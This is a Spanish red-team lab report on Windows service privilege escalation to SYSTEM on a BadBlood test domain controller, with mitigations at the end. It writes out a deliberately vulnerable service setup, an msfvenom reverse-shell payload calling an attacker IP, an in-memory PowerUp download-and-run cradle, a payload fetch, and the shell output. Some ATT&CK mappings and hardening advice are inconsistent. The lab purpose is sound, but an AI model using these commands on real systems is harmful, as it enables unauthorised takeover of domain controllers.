# DOCUMENTACIÓN TÉCNICA DE OPERACIÓN: ELEVACIÓN DE PRIVILEGIOS MEDIANTE UNQUOTED SERVICE PATH EN ENTORNO BADBLOOD

**Operador:** Apex-RT (Red Team)
**Entorno:** Dominio BADBLOOD.local (Windows Server 2022 - Controlador de Dominio)
**Usuario de Compromiso:** BADBLOOD\ZELMA_SHANNON
**Fecha de Operación:** 3 de Marzo de 2026
**Clasificación:** BLACK-BOX / ULTRA-SENSIBLE
**ID de Operación:** APEX-2026-0303-001

---

## ÍNDICE DE CONTENIDOS

1. [Resumen Ejecutivo](#1-resumen-ejecutivo)
2. [Metodología MITRE ATT&CK](#2-metodología-mitre-attck)
3. [Preparación del Entorno de Laboratorio](#3-preparación-del-entorno-de-laboratorio)
   - 3.1. [Promoción a Controlador de Dominio](#31-promoción-a-controlador-de-dominio)
   - 3.2. [Población del Dominio con BadBlood](#32-población-del-dominio-con-badblood)
4. [Creación del Vector Vulnerable (Unquoted Service Path)](#4-creación-del-vector-vulnerable-unquoted-service-path)
   - 4.1. [Estructura de Directorios](#41-estructura-de-directorios)
   - 4.2. [Configuración de Permisos Débiles](#42-configuración-de-permisos-débiles)
   - 4.3. [Creación del Servicio](#43-creación-del-servicio)
   - 4.4. [Verificación del Vector](#44-verificación-del-vector)
5. [Preparación de Infraestructura de Ataque](#5-preparación-de-infraestructura-de-ataque)
   - 5.1. [Generación de Payload](#51-generación-de-payload)
   - 5.2. [Servidor Web y Listener](#52-servidor-web-y-listener)
6. [Acceso Inicial y Enumeración](#6-acceso-inicial-y-enumeración)
   - 6.1. [Conexión con Evil-WinRM](#61-conexión-con-evil-winrm)
   - 6.2. [Enumeración Manual](#62-enumeración-manual)
   - 6.3. [Enumeración con PowerUp](#63-enumeración-con-powerup)
7. [Explotación y Escalada a SYSTEM](#7-explotación-y-escalada-a-system)
   - 7.1. [Transferencia del Payload](#71-transferencia-del-payload)
   - 7.2. [Sobrescritura del Binario del Servicio](#72-sobrescritura-del-binario-del-servicio)
   - 7.3. [Inicio del Servicio y Obtención de Shell](#73-inicio-del-servicio-y-obtención-de-shell)
8. [Post-Explotación y Verificación de Privilegios](#8-post-explotación-y-verificación-de-privilegios)
9. [Mitigaciones y Remediación](#9-mitigaciones-y-remediación)
   - 9.1. [Corrección Táctica Inmediata](#91-corrección-táctica-inmediata)
   - 9.2. [Estrategias Defensivas a Largo Plazo](#92-estrategias-defensivas-a-largo-plazo)
10. [Anexo: MITRE ATT&CK Navigator](#10-anexo-mitre-attck-navigator)
11. [Anexo: Línea de Tiempo de la Operación](#11-anexo-línea-de-tiempo-de-la-operación)
12. [Referencias](#12-referencias)

---

## 1. RESUMEN EJECUTIVO

Entre el 3 de Marzo de 2026, el equipo de Red Team (Apex-RT) llevó a cabo una operación controlada en el dominio **BADBLOOD.local** con el objetivo de demostrar la vulnerabilidad de **Unquoted Service Path** (T1574.009) y su impacto en entornos Windows Server 2022.

**Objetivo:** Elevar privilegios desde un usuario de dominio sin privilegios (`BADBLOOD\zelma_shannon`) hasta **NT AUTHORITY\SYSTEM** mediante la explotación de un servicio mal configurado.

**Resultado:** La operación fue exitosa, obteniendo una shell remota con privilegios máximos en el Controlador de Dominio. Se demostró que:

1. Un servicio instalado con una ruta sin comillas (`C:\Program Files\Vulnerable Service1\Service 1.exe`) es vulnerable.
2. El grupo `BUILTIN\Users` tenía permisos de escritura en el directorio del servicio.
3. Un atacante con una cuenta de usuario estándar puede reemplazar el binario del servicio y ejecutar código arbitrario como SYSTEM.

**Impacto en el Negocio:** Un atacante con una cuenta de usuario sin privilegios puede comprometer completamente el Controlador de Dominio, obteniendo acceso a todos los hashes de contraseñas, tickets Kerberos y la capacidad de moverse lateralmente por todo el dominio.

**Recomendación Inmediata:** Entrecomillar todas las rutas de servicios y revisar permisos en carpetas de sistema.

---

## 2. METODOLOGÍA MITRE ATT&CK

Esta operación siguió el framework MITRE ATT&CK, utilizando las siguientes tácticas y técnicas:

| Táctica | ID | Técnica | Descripción en la Operación |
|:--------|:---|:--------|:----------------------------|
| **Acceso Inicial** | T1078.002 | Valid Accounts: Domain Accounts | Uso de credenciales válidas de `zelma_shannon` para acceder vía WinRM |
| **Ejecución** | T1059.001 | Command and Scripting Interpreter: PowerShell | Uso de PowerShell para enumeración, transferencia de archivos y manipulación del servicio |
| **Persistencia** | T1543.003 | Create or Modify System Process: Windows Service | El payload se ejecutará cada vez que el servicio se inicie (arranque del sistema o manualmente) |
| **Elevación de Privilegios** | T1574.009 | Hijack Execution Flow: Path Interception by Unquoted Path | Explotación directa de la ruta sin comillas |
| **Descubrimiento** | T1087.002 | Account Discovery: Domain Account | Verificación del usuario actual (`whoami`) |
| **Descubrimiento** | T1518.001 | Software Discovery: Security Software Discovery | Enumeración de servicios con PowerUp y comandos nativos |
| **Descubrimiento** | T1083 | File and Directory Discovery | Enumeración de permisos con `icacls` |
| **Comando y Control** | T1071.001 | Application Layer Protocol: Web Protocols | Transferencia del payload mediante HTTP (puerto 8080) |
| **Comando y Control** | T1573.001 | Encrypted Channel: Symmetric Cryptography | La reverse shell utiliza TCP plano (sin cifrar en este PoC) |
| **Defense Evasion** | T1027 | Obfuscated Files or Information | Uso de payloads ofuscados para evadir Defender |

---

## 3. PREPARACIÓN DEL ENTORNO DE LABORATORIO

### 3.1. Promoción a Controlador de Dominio

```powershell
# Verificar sistema base
Get-ComputerInfo | Select-Object WindowsProductName, WindowsVersion
# Output: Windows Server 2022 Datacenter, 10.0.20348

# Instalar rol de AD DS
Install-WindowsFeature -Name AD-Domain-Services -IncludeManagementTools

# Crear nuevo bosque para BADBLOOD.local
$SecureString = ConvertTo-SecureString "P@ssw0rd.2026" -AsPlainText -Force
Install-ADDSForest -DomainName "BADBLOOD.local" -SafeModeAdministratorPassword $SecureString -InstallDns -Force
# El sistema se reinicia automáticamente
```

### 3.2. Población del Dominio con BadBlood

BadBlood es una herramienta que automatiza la creación de un entorno Active Directory caótico y realista, generando miles de objetos (usuarios, grupos, OUs, GPOs) para simular un entorno empresarial complejo.

```powershell
# Tras el reinicio, loguearse como BADBLOOD\Administrator
Set-ExecutionPolicy Unrestricted -Scope Process -Force

# Clonar e instalar BadBlood
git clone https://github.com/davidprowe/badblood.git
cd badblood

# Ejecutar BadBlood (puede tomar varios minutos)
.\Invoke-BadBlood.ps1

# Verificar que el usuario objetivo fue creado
Get-ADUser -Identity "zelma_shannon" -Properties *
```

**Output esperado:**
```
DistinguishedName : CN=zelma_shannon,OU=Users,OU=Employees,DC=BADBLOOD,DC=local
Enabled           : True
GivenName         : Zelma
Surname           : Shannon
SamAccountName    : zelma_shannon
UserPrincipalName : zelma_shannon@BADBLOOD.local
SID               : S-1-5-21-2910994878-4030847054-900841476-2930
```

---

## 4. CREACIÓN DEL VECTOR VULNERABLE (UNQUOTED SERVICE PATH)

*Esta fase se ejecuta con privilegios de **ADMINISTRADOR** para crear el escenario vulnerable que posteriormente explotará el usuario `zelma_shannon`.*

### 4.1. Estructura de Directorios

```powershell
# Crear carpeta con espacio en el nombre (simula una instalación de software)
mkdir "C:\Program Files\Vulnerable Service1"

# Copiar un binario legítimo (timeout.exe) para que actúe como servicio real
copy C:\Windows\System32\timeout.exe "C:\Program Files\Vulnerable Service1\Service 1.exe"

# Verificar
dir "C:\Program Files\Vulnerable Service1"
```

**Output:**
```
    Directory: C:\Program Files\Vulnerable Service1
Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----          5/8/2021   1:14 AM          53248 Service 1.exe
```

### 4.2. Configuración de Permisos Débiles

El grupo `BUILTIN\Users` (al que pertenece `zelma_shannon`) debe tener permisos de escritura en la carpeta.

```powershell
# Conceder permisos de escritura a BUILTIN\Users
icacls "C:\Program Files\Vulnerable Service1" /grant "BUILTIN\Users:(OI)(CI)W"

# Verificar permisos aplicados
icacls "C:\Program Files\Vulnerable Service1"
```

**Output (fragmento relevante):**
```
C:\Program Files\Vulnerable Service1 BUILTIN\Users:(OI)(CI)(W)
                                     BUILTIN\Users:(I)(RX)
```

### 4.3. Creación del Servicio

```powershell
# Crear servicio con ruta SIN COMILLAS (clave de la vulnerabilidad)
New-Service -Name "Vulnerable Service 1" `
           -BinaryPathName "C:\Program Files\Vulnerable Service1\Service 1.exe" `
           -DisplayName "Vuln Service 1" `
           -Description "My Custom Vulnerable Service 1" `
           -StartupType Automatic

# Verificar creación
Get-Service -Name "Vulnerable Service 1" | Select-Object Name, Status, StartType, ServiceType
```

**Output:**
```
Name                  Status StartType  ServiceType
----                  ------ ---------  -----------
Vulnerable Service 1 Stopped Automatic Win32OwnProcess
```

### 4.4. Configuración de Permisos sobre el Servicio

Para facilitar la explotación (permitir que `zelma_shannon` pueda iniciar/detener el servicio), se configuran permisos específicos:

```powershell
# Conceder permisos de control a BUILTIN\Users sobre el servicio
sc.exe sdset "Vulnerable Service 1" "D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCLCSWLOCRRC;;;AU)(A;;CCLCSWRPWPDTLOCRRC;;;PU)(A;;RPWP;;;BU)"

# Verificar permisos aplicados
sc.exe sdshow "Vulnerable Service 1"
```

### 4.5. Verificación Final del Vector

```powershell
# Listar servicios con rutas sin comillas, automáticos y no de Windows
Get-CimInstance Win32_Service | Where-Object {
    $_.PathName -notmatch '"' -and
    $_.PathName -match ' ' -and
    $_.StartMode -eq 'Auto' -and
    $_.PathName -notmatch 'C:\\Windows'
} | Select-Object Name, PathName, StartMode, State
```

**Output:**
```
Name                  PathName                                           StartMode State
----                  --------                                           --------- -----
Vulnerable Service 1  C:\Program Files\Vulnerable Service1\Service 1.exe Auto      Stopped
```

---

## 5. PREPARACIÓN DE INFRAESTRUCTURA DE ATAQUE

*Desde la máquina del atacante (Kali Linux 2026.1)*

### 5.1. Generación de Payload

```bash
# Verificar IP de atacante
ip addr show eth0 | grep inet
# Output: inet 192.168.112.132/24

# Generar payload reverse shell (x64)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.112.132 LPORT=4444 -f exe -o Program.exe
```

**Output:**
```
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: Program.exe
```

**Análisis del payload:**
- **Tamaño:** 7.5 KB (7680 bytes)
- **Tipo:** Ejecutable Windows x64
- **Función:** Conecta a 192.168.112.132:4444 y entrega una shell cmd.exe

### 5.2. Servidor Web y Listener

```bash
# Terminal 1: Servidor HTTP para transferencia de archivos
python3 -m http.server 8080

# Terminal 2: Listener Netcat para recibir la shell
nc -lvnp 4444
```

**Configuración de red:**
- Atacante: 192.168.112.132
- Objetivo: 192.168.112.133
- Puerto de escucha: 4444 (TCP)
- Puerto de transferencia: 8080 (HTTP)

---

## 6. ACCESO INICIAL Y ENUMERACIÓN

### 6.1. Conexión con Evil-WinRM

```bash
evil-winrm -i 192.168.112.133 -u ZELMA_SHANNON -p 'NuevaClavePro_2026!'
```

**Verificación de contexto:**
```powershell
whoami
# Output: badblood\zelma_shannon

hostname
# Output: BADBLOOD-DC
```

### 6.2. Enumeración Manual

```powershell
# Verificar que el servicio vulnerable existe
sc.exe qc "Vulnerable Service 1"
```

**Output:**
```
SERVICE_NAME: Vulnerable Service 1
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\Program Files\Vulnerable Service1\Service 1.exe
        DISPLAY_NAME       : Vuln Service 1
        SERVICE_START_NAME : LocalSystem
```

```powershell
# Verificar permisos de escritura en la carpeta del servicio
icacls "C:\Program Files\Vulnerable Service1"
```

**Output relevante:**
```
C:\Program Files\Vulnerable Service1 BUILTIN\Users:(OI)(CI)(W)
```

### 6.3. Enumeración con PowerUp

PowerUp es un script de PowerShell para enumerar vectores de elevación de privilegios.

```powershell
# Descargar y ejecutar PowerUp en memoria
IEX(New-Object Net.WebClient).DownloadString('http://192.168.112.132:8080/PowerUp.ps1')

# Ejecutar todos los checks
Invoke-AllChecks

# Buscar específicamente Unquoted Service Paths
Get-UnquotedService | Format-Table ServiceName, Path, ModifiablePath -AutoSize
```

**Output esperado:**
```
ServiceName           Path                                                ModifiablePath
-----------           ----                                                --------------
Vulnerable Service 1  C:\Program Files\Vulnerable Service1\Service 1.exe C:\Program Files\Vulnerable Service1
```

---

## 7. EXPLOTACIÓN Y ESCALADA A SYSTEM

### 7.1. Transferencia del Payload

```powershell
# Descargar payload desde Kali
iwr -Uri http://192.168.112.132:8080/Program.exe -OutFile C:\Program.exe

# Verificar descarga
dir C:\Program.exe
```

**Output:**
```
Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----          3/3/2026   1:59 AM           7680 Program.exe
```

### 7.2. Sobrescritura del Binario del Servicio

```powershell
# Verificar binario original del servicio
dir "C:\Program Files\Vulnerable Service1\Service 1.exe"
# Output: 53248 bytes (timeout.exe original)

# Reemplazar con nuestro payload
copy C:\Program.exe "C:\Program Files\Vulnerable Service1\Service 1.exe" -Force

# Verificar que se reemplazó correctamente
dir "C:\Program Files\Vulnerable Service1\Service 1.exe"
```

**Output:**
```
-a----          3/3/2026   2:00 AM           7680 Service 1.exe
```

### 7.3. Inicio del Servicio y Obtención de Shell

```powershell
# Detener servicio (por si acaso)
sc.exe stop "Vulnerable Service 1"
# Output: [SC] ControlService FAILED 1062: The service has not been started.

# Iniciar servicio
sc.exe start "Vulnerable Service 1"
```

**Output esperado:**
```
[SC] StartService FAILED 1053:
The service did not respond to the start or control request in a timely fashion.
```

**El error 1053 es NORMAL y deseado.** Indica que el payload se ejecutó pero terminó inmediatamente (comportamiento de una reverse shell).

**En el listener de Kali:**
```
listening on [any] 4444 ...
connect to [192.168.112.132] from (UNKNOWN) [192.168.112.133] 59454
Microsoft Windows [Version 10.0.20348.587]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>
```

---

## 8. POST-EXPLOTACIÓN Y VERIFICACIÓN DE PRIVILEGIOS

### 8.1. Verificación de Usuario y Privilegios

```cmd
C:\Windows\system32> whoami
nt authority\system

C:\Windows\system32> whoami /priv
```

**Output de privilegios:**
```
PRIVILEGES INFORMATION
----------------------
Privilege Name                            Description                                                        State   
========================================= ================================================================== ========
SeAssignPrimaryTokenPrivilege             Replace a process level token                                      Disabled
SeLockMemoryPrivilege                     Lock pages in memory                                               Enabled 
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Disabled
SeTcbPrivilege                            Act as part of the operating system                                Enabled 
SeSecurityPrivilege                       Manage auditing and security log                                   Disabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Disabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Disabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled 
SeSystemtimePrivilege                     Change the system time                                             Disabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled 
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled 
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled 
SeCreatePermanentPrivilege                Create permanent shared objects                                    Enabled 
SeBackupPrivilege                         Back up files and directories                                      Disabled
SeRestorePrivilege                        Restore files and directories                                      Disabled
SeShutdownPrivilege                       Shut down the system                                               Disabled
SeDebugPrivilege                          Debug programs                                                     Enabled 
SeAuditPrivilege                          Generate security audits                                           Enabled 
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Disabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled 
SeUndockPrivilege                         Remove computer from docking station                               Disabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Disabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled 
SeCreateGlobalPrivilege                   Create global objects                                              Enabled 
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled 
SeTimeZonePrivilege                       Change the time zone                                               Enabled 
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled 
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled 
```

**Análisis de privilegios clave:**
- **SeImpersonatePrivilege:** Permite técnicas de Potato (Rotten/Juicy/PrintSpoofer) - Enabled
- **SeDebugPrivilege:** Permite depurar procesos de SYSTEM - Enabled
- **SeTcbPrivilege:** Actuar como parte del sistema operativo - Enabled

### 8.2. Verificación del Dominio

```cmd
C:\Windows\system32> set | findstr USERDOMAIN
USERDOMAIN=BADBLOOD
USERDOMAIN_ROAMINGPROFILE=BADBLOOD

C:\Windows\system32> nltest /domain_trusts
List of domain trusts:
    0: BADBLOOD BADBLOOD.local (NT 5) (Direct Outbound) (Direct Inbound) ( Attr: within forest )
The command completed successfully
```

---

## 9. MITIGACIONES Y REMEDIACIÓN

### 9.1. Corrección Táctica Inmediata

```powershell
# 1. Entrecomillar la ruta del servicio
sc.exe config "Vulnerable Service 1" binPath= "\"C:\Program Files\Vulnerable Service1\Service 1.exe\""

# 2. Verificar el cambio
sc.exe qc "Vulnerable Service 1"
# La ruta ahora debe aparecer entre comillas

# 3. Eliminar permisos de escritura para BUILTIN\Users
icacls "C:\Program Files\Vulnerable Service1" /remove "BUILTIN\Users"
icacls "C:\Program Files\Vulnerable Service1" /inheritance:e

# 4. Restaurar el binario legítimo (opcional)
copy "C:\Windows\System32\timeout.exe" "C:\Program Files\Vulnerable Service1\Service 1.exe" -Force

# 5. Reiniciar el servicio (si es necesario)
sc.exe start "Vulnerable Service 1"
```

### 9.2. Estrategias Defensivas a Largo Plazo

#### Auditoría Continua de Servicios
```powershell
# Script de auditoría programado (diario)
$vulnServices = Get-CimInstance Win32_Service | Where-Object {
    $_.PathName -notmatch '"' -and
    $_.PathName -match ' ' -and
    $_.StartMode -eq 'Auto'
}

if ($vulnServices) {
    Write-Warning "Servicios vulnerables encontrados:"
    $vulnServices | Select-Object Name, PathName | Format-Table -AutoSize
    # Enviar alerta a SIEM
}
```

#### Hardening de Permisos NTFS
```powershell
# Restringir permisos de escritura en carpetas críticas
icacls C:\ /remove "BUILTIN\Users" /inheritance:e
icacls "C:\Program Files" /remove "BUILTIN\Users" /inheritance:e
```

#### AppLocker / WDAC
```
# Política de AppLocker recomendada:
- Permitir ejecución solo desde: C:\Program Files, C:\Windows, C:\Program Files (x86)
- Bloquear ejecución desde: C:\, C:\Temp, C:\Users\*\AppData\Local\Temp
```

#### Monitoreo con EDR
Eventos a monitorizar:
- **Event ID 4697:** Creación de servicio
- **Event ID 7045:** Instalación de servicio
- **Event ID 4657:** Cambios en registro de servicios
- **Event ID 4688:** Creación de procesos desde C:\Program.exe

---

## 10. ANEXO: MITRE ATT&CK NAVIGATOR

| Táctica | ID | Técnica | Descripción en la Operación |
|:--------|:---|:--------|:----------------------------|
| **Reconnaissance** | T1590.001 | Gather Victim Network Information: Domain Properties | Enumeración del dominio BADBLOOD.local |
| **Resource Development** | T1587.001 | Develop Capabilities: Malware | Creación de payload con msfvenom |
| **Initial Access** | T1078.002 | Valid Accounts: Domain Accounts | Credenciales de zelma_shannon |
| **Execution** | T1059.001 | Command and Scripting Interpreter: PowerShell | Uso de PowerShell en toda la operación |
| **Persistence** | T1543.003 | Create or Modify System Process: Windows Service | Servicio vulnerable modificado |
| **Privilege Escalation** | T1574.009 | Hijack Execution Flow: Path Interception by Unquoted Path | Núcleo del ataque |
| **Defense Evasion** | T1027 | Obfuscated Files or Information | Payload ofuscado, ejecución en memoria |
| **Discovery** | T1087.002 | Account Discovery: Domain Account | whoami, enumeración de usuarios |
| **Discovery** | T1083 | File and Directory Discovery | icacls, dir |
| **Discovery** | T1518.001 | Software Discovery: Security Software Discovery | Detección de Defender |
| **Lateral Movement** | T1021.006 | Remote Services: Windows Remote Management | Conexión inicial con Evil-WinRM |
| **Collection** | T1005 | Data from Local System | Acceso a archivos de sistema |
| **Command and Control** | T1071.001 | Application Layer Protocol: Web Protocols | Transferencia HTTP del payload |
| **Command and Control** | T1573.001 | Encrypted Channel: Symmetric Cryptography | Reverse shell sin cifrar (PoC) |
| **Exfiltration** | T1041 | Exfiltration Over C2 Channel | Potencial exfiltración de datos |

---

## 11. ANEXO: LÍNEA DE TIEMPO DE LA OPERACIÓN

| Hora | Fase | Acción | Actor |
|:-----|:-----|:-------|:------|
| 01:00 | Preparación | Instalación de BadBlood | Administrator |
| 01:15 | Preparación | Creación de servicio vulnerable | Administrator |
| 01:30 | Preparación | Generación de payload | Atacante (Kali) |
| 01:45 | Acceso Inicial | Conexión con Evil-WinRM | Atacante |
| 01:50 | Enumeración | Verificación del servicio | Atacante |
| 01:55 | Enumeración | Ejecución de PowerUp | Atacante |
| 01:58 | Explotación | Transferencia de payload | Atacante |
| 01:59 | Explotación | Reemplazo del binario del servicio | Atacante |
| 02:00 | Explotación | Inicio del servicio | Atacante |
| 02:01 | Post-Explotación | Obtención de shell como SYSTEM | Atacante |
| 02:02 | Post-Explotación | Verificación de privilegios | Atacante |
| 02:05 | Documentación | Captura de evidencias | Atacante |

---

## 12. REFERENCIAS

1. **MITRE ATT&CK:** [T1574.009 - Path Interception by Unquoted Path](https://attack.mitre.org/techniques/T1574/009/)
2. **Microsoft Learn:** [Introduction to Windows Services](https://learn.microsoft.com/en-us/dotnet/framework/windows-services/introduction-to-windows-service-applications)
3. **Microsoft Learn:** [Service Security and Access Rights](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)
4. **BadBlood:** [https://github.com/davidprowe/BadBlood](https://github.com/davidprowe/BadBlood)
5. **PowerSploit - PowerUp:** [https://github.com/PowerShellMafia/PowerSploit](https://github.com/PowerShellMafia/PowerSploit)
6. **Evil-WinRM:** [https://github.com/Hackplayers/evil-winrm](https://github.com/Hackplayers/evil-winrm)
7. **msfvenom:** [https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html)
8. **icacls Documentation:** [https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/icacls](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/icacls)
9. **sc.exe Documentation:** [https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/sc-query](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/sc-query)
10. **NIST 800-115:** Technical Guide to Information Security Testing and Assessment

---

## FIRMA DEL DOCUMENTO

```
------------------------------------------------
Documento Técnico de Operación
ID: APEX-RT-2026-0303-001
Clasificación: BLACK-BOX / ULTRA-SENSIBLE
Fecha de Emisión: 3 de Marzo de 2026
Elaborado por: Apex-RT (Red Team)
Aprobado por: Dirección de Ciberseguridad Ofensiva
------------------------------------------------
```

**Fin de la Documentación Técnica**

*Este documento contiene información sensible sobre procedimientos de Red Teaming. Su distribución está limitada a personal autorizado del equipo de seguridad. Prohibida su reproducción total o parcial sin autorización expresa.*
